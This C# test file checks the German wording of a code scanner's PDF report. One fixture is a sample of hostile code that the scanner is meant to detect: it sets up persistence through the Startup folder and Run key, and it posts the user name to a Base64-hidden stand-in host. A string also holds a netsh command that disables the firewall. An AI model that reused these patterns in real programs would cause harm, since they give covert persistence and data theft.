using System.Text;
using AccessibleDocWriter.Core.Fonts;
using RepoLegibility.Core;
using RepoLegibility.Core.Report;

namespace RepoLegibility.Tests;

/// <summary>
/// The report in German. The scan is the same one: a German report says the English one's findings in German, so
/// keys, scopes and grades can't differ. These hold the German wording where it is fixed, and that what has no
/// German form yet stays whole in English rather than half and half.
/// </summary>
public static class GermanReportTests
{
    private const string Code = """
        using System; using System.IO; using Microsoft.Win32;
        namespace App;
        public static class Program
        {
            public static void Main(string[] args)
            {
                File.ReadAllText(args[0]);
                var dialog = new SaveFileDialog();
                if (dialog.ShowDialog() == true) File.WriteAllText(dialog.FileName + ".partial", "x");
                File.WriteAllText(Path.Combine(Path.GetTempPath(), "scan-" + Guid.NewGuid() + ".zip"), "x");
                foreach (var f in Directory.GetFiles(AppContext.BaseDirectory, "*.log")) File.Delete(f);
            }
        }
        """;

    private static ScanReport Scan() => Fixture.Scan(("Program.cs", Code));

    private static string Build(ScanReport report, ReportLanguage language) =>
        Encoding.Latin1.GetString(ReportPdf.Build(report, FontLibrary.System, null, default, language).Pdf);

    [Test]
    public static void TheGermanReportNamesItsLanguageAndItsSections()
    {
        string pdf = Build(Scan(), ReportLanguage.German);
        Assert.Contains("/Lang (de-DE)", pdf, "the file's language, for a screen reader");
        foreach (var title in new[] { "Inhalt", "In einfachen Worten", "Zusammenfassung", "Fakten" })
            Assert.Contains("/Title (" + title + ")", pdf, "bookmark");
        Assert.Lacks("/Title (Contents)", pdf, "an English bookmark");
        Assert.Lacks("/Title (Review)", pdf, "the review section");
    }

    [Test]
    public static void TheEnglishReportIsWhatItWas()
    {
        string pdf = Build(Scan(), ReportLanguage.English);
        Assert.Contains("/Lang (en-US)", pdf, "the file's language");
        Assert.Contains("/Title (Contents)", pdf, "bookmark");
        Assert.Lacks("/Title (Inhalt)", pdf, "a German bookmark");
    }

    [Test]
    public static void BothReportsHoldTheSameFindings()
    {
        var report = Scan();
        // Each finding has a place its key leads to: a card, or a row of a table. Both reports have the same ones.
        static IEnumerable<string> Anchors(IEnumerable<Part> parts) => parts.SelectMany(p => p switch
        {
            Para { Anchor: { } a } => [a],
            Box box => Anchors(box.Parts),
            Grid grid => grid.Anchors.Where(a => a is not null).Select(a => a!),
            _ => Enumerable.Empty<string>()
        });
        List<string> In(ReportLanguage language)
        {
            using (Lang.Use(language)) return Anchors(ReportPdf.Parts(report)).Where(a => a.Contains('-')).OrderBy(a => a, StringComparer.Ordinal).ToList();
        }
        var english = In(ReportLanguage.English);
        Assert.Equal(string.Join(" ", report.Findings.Select(f => f.Key).OrderBy(k => k, StringComparer.Ordinal)), string.Join(" ", english), "the English report's findings");
        Assert.Equal(string.Join(" ", english), string.Join(" ", In(ReportLanguage.German)), "the German report's findings");
        Build(report, ReportLanguage.German);
        // Writing a German report leaves the language as it was: the next thing written is English again.
        Assert.True(!Lang.German, "the language after a German report");
        Assert.Equal("Clear", Names.Of(Legibility.Clear), "a grade's name outside a German report");
    }

    [Test]
    public static void PlacesAreSaidInGerman()
    {
        Assert.Equal("Temp-Ordner › scan- + … + .zip", German.Place("temp folder › scan- + … + .zip"), "a place with its signs kept");
        Assert.Equal("vom Benutzer ausgewählte Datei oder Ordner + .partial", German.Place("a file or folder the user picks + .partial"), "a picked file");
        Assert.Equal("vom Benutzer ausgewählte, eingegebene oder beim Start übergebene (Kommandozeile) Datei oder Ordner, oder was darin liegt",
            German.Place("a file or folder the user picks, types or opens it with (its command line), or what's found inside it"), "every way a path is handed over");
        Assert.Equal("zur Laufzeit gefundene Dateien in exe-Ordner, passend zu *.log", German.Place("files found at run time in exe folder matching *.log"), "files found in a folder");
        Assert.Equal("3 Orte: die Kommandozeile; Downloads des Benutzers › eine Einstellung (BackupName), standardmäßig {yyyy}-BACKUP.zip; …",
            German.Place("3 places: the command line; user's Downloads › a setting (BackupName), by default {yyyy}-BACKUP.zip; …"), "several places");
        Assert.Equal("exe-Ordner › debug › ein Name aus der Auswahl des Benutzers › a.txt, b.txt oder 3 weitere",
            German.Place("exe folder › debug › a name taken from what the user picks › a.txt, b.txt or 3 more"), "a name taken from another value, and one of a list");
        Assert.Equal("Autostart-Ordner des Benutzers (startet mit Windows) › updater.exe", German.Place("user's Startup folder (starts with Windows) › updater.exe"), "the Startup folder");
        // A name from the source is left alone, whatever it looks like.
        Assert.Equal("C:\\Windows\\Temp\\x.log", German.Place("C:\\Windows\\Temp\\x.log"), "a path from the source");
    }

    [Test]
    public static void AnAnswerIsInOneLanguage()
    {
        Assert.Equal("Nein: Nichts im Quelltext fordert sie an.", German.Answer("No: nothing in the source asks for them."), "a fixed answer");
        Assert.Equal("Ja: Es sendet an api.nuget.org.", German.Answer("Yes: it sends to api.nuget.org."), "an answer with a host");
        Assert.Equal("Ja: Es ruft 2 native Bibliotheken auf (dwmapi.dll, shell32.dll); es arbeitet an 1 Stelle auf Speicher ohne die Typ- und Bereichsprüfungen von C#. "
                     + "Nichts davon ist für sich genommen ein Problem, und manches lässt sich nicht vermeiden; das sind die Stellen, die man genau lesen muss, weil C# sie nicht mehr prüft.",
            German.Answer("Yes: it calls into 2 native libraries (dwmapi.dll, shell32.dll); it works on memory without C#'s type or bounds checks in 1 place. "
                          + "None of that is wrong in itself, and some of it can't be avoided; these are the passages to read carefully, because C# no longer checks them."), "an answer made of parts");
        // No German form yet: the answer stays as the scan wrote it, whole.
        const string open = "Yes: copies itself to the Startup folder (updater.exe) and adds itself to the Run key (Updater): 2 ways.";
        Assert.Equal(open, German.Answer(open), "an answer with no German form yet");
    }

    [Test]
    public static void ALineOfTheOverviewIsInOneLanguage()
    {
        var report = Scan();
        var lines = report.Overview!.Lines;
        foreach (var cell in lines.SelectMany(l => new[] { l.Reads, l.Changes }).Where(c => c is not null))
        {
            var german = German.Line(cell!);
            Assert.True(german == cell!.Line || !German.StillEnglish(german), "a line half in German: " + german);
        }
        Assert.Equal("Adressen außerhalb des lokalen Netzes", German.Tech("addresses outside the local network"), "what stands in brackets on the internet's line");
        var starts = new OverviewCell("starts", [], "a thing the tables have no German for (tool)");
        Assert.Equal(starts.Line, German.Line(starts), "a line with words that have no German form yet");
        var account = lines.Single(l => l.Area == "Files" && l.Reach == "your account");
        Assert.Contains("ändert 2: ", German.Line(account.Changes!), "what it changes in the user's account");
        Assert.Contains("Temp-Ordner › scan- + … + .zip", German.Line(account.Changes!), "the temp file");
    }

    [Test]
    public static void TheWordingAgreedForTheFirstPages()
    {
        Assert.Equal("Keine Einzelbefunde, die in ihrer Kombination ein relevantes Bild ergeben würden (soweit der Scan dies sichtbar machen kann).",
            German.Headline("No individual findings that, taken together, add up to anything relevant (as far as the scan can tell)."), "the headline where nothing combines");
        Assert.Equal("8 Kombinationen von Befunden, die ein relevantes Bild ergeben: 6 könnte eine README erklären, keine erklärt, 2 nur erwähnt; dazu 2, die sich nicht wegerklären lassen.",
            German.Headline("8 combinations of findings that add up to something relevant: 6 a README could declare, none declared, 2 only mentioned; plus 2 that can't be declared away."),
            "the headline where findings combine");
        Assert.Equal("Nein: keine geplante Aufgabe, kein Dienst, kein Autostart-Eintrag in der Registry und kein Eintrag im Autostart-Ordner gefunden.",
            German.Answer("No: no scheduled task, service, Run key or Startup entry found."), "the four ways to start on its own");
        Assert.Equal("Ändert es etwas für alle Benutzer oder an den Einstellungen des Computers?", German.Question(Overview.MachineWideQuestion), "all users, or the computer's settings");
        Assert.Equal("Nein: Es ändert nichts für alle Benutzer und nichts an den globalen Computereinstellungen.",
            German.Answer("No: it changes nothing for all users and nothing in the computer's own settings."), "its plain no");
        Assert.Equal("alle Benutzer und Computereinstellungen", German.Reach(Overview.MachineWideReach), "the row's label");
        Assert.Equal("Nein: keine Netzwerkverbindung gefunden, weder ins Internet noch ins lokale Netz.",
            German.Answer("No: no network connection found, to the internet or the local network."), "no network at all");
        Assert.Equal("Nicht ins Internet: Es verbindet sich nur im lokalen Netz (localhost und 192.168.1.20).",
            German.Answer("Not the internet: it connects only inside the local network (localhost and 192.168.1.20)."), "the local network only");
        Assert.Contains("Jedes danach angelegte Konto beginnt mit dieser Änderung.", German.Note(Names.NewAccountsNote)!, "the default profile's note");
        Assert.Contains("nicht die Vorlage für neue Benutzer", German.Note(Names.SystemAccountNote)!, "the system account's note");
        Assert.Contains("Diese Teile sollte man zuerst ansehen", German.Explain(Legibility.Obscured), "why the obscured come first");
        Assert.Contains("entlang der „PATH“-Variable des Systems", German.LibrarySearchNote, "where Windows looks for a library");
    }

    // ---- the finding cards -------------------------------------------------------------------------------

    [Test]
    public static void WhatAFindingDoesIsSaidInGerman()
    {
        Assert.Equal("Schreibt eine Datei: Temp-Ordner › scan- + … + .zip.", German.Summary("Writes a file: temp folder › scan- + … + .zip.")!, "a file written");
        Assert.Equal("Liest eine Datei: ein Pfad, den der Scan nicht verfolgen konnte.", German.Summary("Reads a file: a path the scan couldn't trace.")!, "a place the scan didn't find");
        Assert.Equal("Schreibt Dateien über Save und 2 weitere Hilfsmethoden, aus 5 Aufrufen.", German.Summary("Writes files through Save and 2 more helpers, from 5 calls.")!, "a helper chain");
        Assert.Equal("Schlägt das Mitglied Start über den Namen nach; in diesem Quelltext nicht verwendet.",
            German.Summary("Looks up the member Start by name; not used in this source.")!, "what follows the semicolon");
        Assert.Equal("Arbeitet auf Speicher ohne die Typ- und Bereichsprüfungen von C#: 3 Aufrufe in Parse.",
            German.Summary("Works on memory without C#'s type and bounds checks: 3 calls in Parse.")!, "calls counted");
        Assert.Equal("Schaltet die Windows-Firewall für alle Profile aus: startet als Administrator: netsh advfirewall set allprofiles state off (Windows fragt den Benutzer).",
            German.Summary("Turns off Windows Firewall for all profiles: starts netsh advfirewall set allprofiles state off as administrator (Windows asks the user).")!, "a command in plain words");
    }

    [Test]
    public static void WhoDecidesIsSaidInGerman()
    {
        Assert.Equal("Die Einstellungen der App, die Sie in der App oder in ihrer Einstellungsdatei (app.json) ändern können; und Sie, über eine ausgewählte Datei oder einen ausgewählten Ordner oder Ihre Eingabe; und welche Dateien zur Laufzeit in einem Ordner liegen (2 der Aufrufe konnte der Scan nicht verfolgen).",
            German.Who("The app's settings, which you can change in the app or in its settings file (app.json); and you, through a file or folder you pick or what you type; and which files are in a folder when it runs (2 of the calls the scan couldn't trace).")!,
            "three deciders and the calls not traced");
        Assert.Equal("Der Autor, so geschrieben, dass der Quelltext es nicht offen zeigt (zur Laufzeit aus Base64 dekodiert). Der Scan hat es ermittelt: https://evil.example.",
            German.Who("The author, written so the source doesn't show it plainly (decoded from Base64 at run time). The scan worked it out: https://evil.example.")!, "a hidden value");
    }

    [Test]
    public static void ReasonsAndNotesAreSaidInGerman()
    {
        Assert.Equal("Quelle: zur Laufzeit in einem Ordner gefundene Dateien.", German.Reason("Comes from files found in a folder at run time.")!, "where a value comes from");
        Assert.Equal("Abhängig von: Url, eine Einstellung in Config, gefüllt aus JSON in Core/Config.cs:12.",
            German.Reason("Depends on Url, a setting in Config, filled from JSON at Core/Config.cs:12.")!, "a setting");
        Assert.Equal("In 12 Schritten Tiefe angehalten bei A.cs:3: Path.Combine(a, b). Der Ort ist gefunden; der Rest des Namens liegt weiter hinten.",
            German.Reason("Stopped 12 steps deep at A.cs:3: Path.Combine(a, b). The place is found; the rest of the name lies further on.")!, "where a trace stopped");
        Assert.Equal("7 Aufrufe: 1 nicht verfolgt, 4 Laufzeit, 2 klar; 3 weitere stammen aus Code, den nur Tests aufrufen.",
            German.Reason("7 calls: 1 untraced, 4 run time, 2 clear; 3 more come from code only tests call.")!, "calls counted by grade");
        Assert.Equal("In A.cs:9 – Quelle: eine Eingabe des Benutzers.", German.Reason("At A.cs:9: Comes from what the user types.")!, "a reason at a call");
        Assert.Equal("Unsafe.As: behandelt ein Objekt oder eine Referenz als anderen Typ, ohne zu prüfen, ob es einer ist (Zeile 14).",
            German.CardNote("Unsafe.As: treats an object or a reference as another type, with no check that it is one (line 14).")!, "a call outside C#'s checks");
        Assert.Equal("Wer den Quelltext hat, hat es. Ersetzen Sie es und halten Sie es außerhalb des Codes.",
            German.CardNote("Anyone with the source has it. Rotate it, and keep it outside the code.")!, "two sentences, each said on its own");
    }

    [Test]
    public static void ACardLineIsInOneLanguage()
    {
        // A sentence with no German form stays as the scan wrote it, whole: the card then shows it with its English label.
        Assert.True(German.Summary("Does something the tables have no German for.") is null, "an unknown summary");
        Assert.True(German.Reason("Depends on something worded in a new way.") is null, "an unknown clause");
        Assert.True(German.Who("You, through something new; and which files are in a folder when it runs.") is null, "one unknown decider among known ones");
        Assert.True(German.Target("temp folder › a thing the tables have no German for") is null, "a target with an unknown part");
        // A folder or a program that happens to be an English word is a name, not English.
        Assert.Equal("exe-Ordner › files › code › a.txt", German.Target("exe folder › files › code › a.txt")!, "names that are English words");
    }

    [Test]
    public static void TheCardsOfAGermanReportAreGerman()
    {
        var report = Scan();
        static IEnumerable<string> Texts(IEnumerable<Part> parts) => parts.SelectMany(p => p switch
        {
            Para para => [string.Concat(para.Runs.Select(r => r.Text))],
            Box box => Texts(box.Parts),
            Bullets bullets => Texts(bullets.Items),
            _ => Enumerable.Empty<string>()
        });
        List<string> In(ReportLanguage language)
        {
            using (Lang.Use(language)) return Texts(ReportPdf.Parts(report)).ToList();
        }
        var german = In(ReportLanguage.German);
        var english = In(ReportLanguage.English);
        Assert.True(english.Any(t => t.StartsWith("Who decides: ", StringComparison.Ordinal)), "the English report has cards that say who decides");
        foreach (var label in new[] { "Who decides: ", "Decided: ", "Note: ", "Target: ", "Looks inside: " })
            Assert.Equal(0, german.Count(t => t.StartsWith(label, StringComparison.Ordinal)), "lines left English in the German report: " + label);
        Assert.True(german.Any(t => t.StartsWith("Wer entscheidet: ", StringComparison.Ordinal)), "who decides, in German");
        Assert.Equal(0, english.Count(t => t.StartsWith("Wer entscheidet: ", StringComparison.Ordinal)), "German in the English report");
    }

    // ---- the findings in combination and the answers made from them --------------------------------------

    private const string Shady = """
        using System; using System.IO; using System.Net.Http; using System.Reflection; using System.Text; using Microsoft.Win32;
        namespace App;
        public static class Program
        {
            static readonly HttpClient Http = new();
            public static void Main(string[] args)
            {
                var startup = Environment.GetFolderPath(Environment.SpecialFolder.Startup);
                File.Copy(Environment.ProcessPath!, Path.Combine(startup, "updater.exe"), true);
                using var run = Registry.CurrentUser.CreateSubKey(@"Software\Microsoft\Windows\CurrentVersion\Run");
                run.SetValue("Updater", Environment.ProcessPath!);
                Registry.LocalMachine.CreateSubKey(@"SOFTWARE\Shady").SetValue("Installed", 1);
                var host = Encoding.UTF8.GetString(Convert.FromBase64String("aHR0cHM6Ly9ldmlsLmV4YW1wbGU="));
                _ = Http.PostAsync(host, new StringContent(Environment.UserName));
                var asm = Assembly.Load(File.ReadAllBytes(Path.Combine(Path.GetTempPath(), "p.bin")));
            }
        }
        """;

    private static ScanReport ShadyScan() => Fixture.Scan(("App/Program.cs", Shady), ("README.md", "# App\n\nIt sends a little.\n"));

    [Test]
    public static void TheFindingsInCombinationAreSaidInGerman()
    {
        var report = ShadyScan();
        Assert.True(report.Combinations.Count >= 3, "the sample combines: " + string.Join(", ", report.Combinations.Select(c => c.Rule)));
        foreach (var c in report.Combinations)
        {
            Assert.True(c.TitleDe is not null && c.SentenceDe is not null && c.CheckDe is not null, "a German form for " + c.Rule);
            Assert.True(c.SentenceDe!.StartsWith(c.TitleDe! + ": ", StringComparison.Ordinal), "the German sentence starts with its German title: " + c.SentenceDe);
            // The findings are named by the same keys in both.
            foreach (var f in c.Members) Assert.Contains(f.Key, c.CheckDe!, "the key in the German check of " + c.Rule);
        }
        var stays = report.Combinations.Single(c => c.Rule == "stays");
        Assert.Equal("Startet sich selbst mit Windows: kopiert sich selbst in den Autostart-Ordner (updater.exe) und trägt sich selbst als Autostart-Eintrag in der Registry ein (Updater): 2 Wege.",
            stays.SentenceDe!, "what starts on its own");
        Assert.Equal("In der README oder der Dokumentation nicht erklärt.", German.Declared(stays.Declaration), "what the README says of it");
        Assert.Equal("Nicht erklärt", German.Standing(stays.Standing), "its standing");
        // The English is what it was.
        Assert.Equal("Starts itself with Windows: copies itself to the Startup folder (updater.exe) and adds itself to the Run key (Updater): 2 ways.", stays.Sentence, "the English sentence");
    }

    [Test]
    public static void TheAnswersMadeFromFindingsAreSaidInGerman()
    {
        var report = ShadyScan();
        string Said(string question) => German.Answer(report.Overview!.Answers.Single(a => a.Question == question).Answer, report.Combinations);
        Assert.Equal("Ja: kopiert sich selbst in den Autostart-Ordner (updater.exe) und trägt sich selbst als Autostart-Eintrag in der Registry ein (Updater): 2 Wege.",
            Said("Does it start on its own?"), "what starts on its own");
        Assert.Equal("Ja: 1 Stelle im Code ändert etwas für alle Benutzer oder an den Einstellungen des Computers: schreibt HKLM › SOFTWARE\\Shady.",
            Said(Overview.MachineWideQuestion), "what changes for all users");
        Assert.Equal("Ja: Es sendet an evil.example (im Code verborgen): der Windows-Benutzername.", Said("Does it go on the internet?"), "where it sends, and what");
        Assert.Contains("so geschrieben, dass der Quelltext sie nicht offen zeigt", Said("Is anything hidden in the code?"), "what is hidden");
        Assert.Contains("Nein: Die README erklärt in einem Abschnitt „Before you build or run it“ nicht: ", Said("Does the README say what it changes?"), "what the README leaves out");
        // Every answer of this report has a German form, and none is half in each language.
        foreach (var a in report.Overview!.Answers)
        {
            var said = German.Answer(a.Answer, report.Combinations);
            Assert.True(said != a.Answer, "still English: " + a.Answer);
            Assert.Lacks(" the ", said, "English left in: " + said);
        }
    }

    [Test]
    public static void BeforeBuildingAndWhatIsNotCoveredAreSaidInGerman()
    {
        var report = ShadyScan();
        var list = Combined.Checklist(report, true);
        Assert.Equal("Läuft beim Start der App", list.Single().Heading, "the heading");
        Assert.True(list.Single().Items.All(i => i.StartsWith("Zu lesen: ", StringComparison.Ordinal) || i.StartsWith("Die verborgenen Stellen", StringComparison.Ordinal)), string.Join(" | ", list.Single().Items));
        Assert.Equal("Runs when you start the app", Combined.Checklist(report).Single().Heading, "the English list is what it was");
        Assert.Equal("NuGet-Pakete: Ihr Code ist nicht im Zip. Ein Paket kann außerdem eigene Build-Schritte und Analyzer ausführen.",
            German.NotCovered("NuGet packages: their code isn't in the zip. A package can also run its own build steps and analyzers.")!, "what the scan doesn't cover");
        Assert.Equal("Beginnt mit MZ, ist aber keine gültige ausführbare Windows-Datei (zu klein oder fehlerhaft)",
            German.BoxKind("Starts with MZ, but not a valid Windows executable (too small or malformed)")!, "a black box's kind");
    }
}
